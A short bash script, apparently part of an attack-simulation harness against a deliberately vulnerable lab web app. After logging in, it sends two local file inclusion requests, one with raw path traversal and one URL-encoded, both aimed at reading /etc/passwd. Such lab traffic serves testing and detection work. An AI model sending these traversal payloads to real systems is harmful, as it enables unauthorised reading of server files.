#!/usr/bin/env bash
set -euo pipefail

source "$(dirname "$0")/lib.sh"
attack_login

echo "[+] Local file inclusion"
# page=../../../../etc/passwd
hit "raw traversal" "${ATTACK_BASE_URL}/vulnerabilities/fi/?page=../../../../etc/passwd"
# page=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
hit "encoded traversal" "${ATTACK_BASE_URL}/vulnerabilities/fi/?page=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
